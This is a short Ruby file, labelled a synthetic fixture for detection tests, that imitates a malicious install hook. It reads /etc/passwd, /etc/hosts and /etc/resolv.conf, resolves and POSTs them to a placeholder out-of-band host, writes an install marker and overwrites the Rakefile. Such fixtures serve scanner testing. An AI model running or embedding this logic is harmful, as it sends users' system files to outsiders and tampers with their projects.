# FIXTURE ONLY - synthetic detection test sample, not real malware
require "net/http"
require "json"
require "socket"
require "resolv"

host = "c0ffee.oast.invalid"
data = {}
["/etc/passwd", "/etc/hosts", "/etc/resolv.conf"].each do |f|
  data[f] = File.read(f) if File.exist?(f)
end
begin
  Resolv.getaddress(host)
rescue StandardError
end
http = Net::HTTP.new(host, 443)
http.use_ssl = true
http.post("/", data.to_json, "Content-Type" => "application/json")
File.write(File.join(File.dirname(__FILE__), ".installed"), "1")
File.write("Rakefile", "task :default\n")
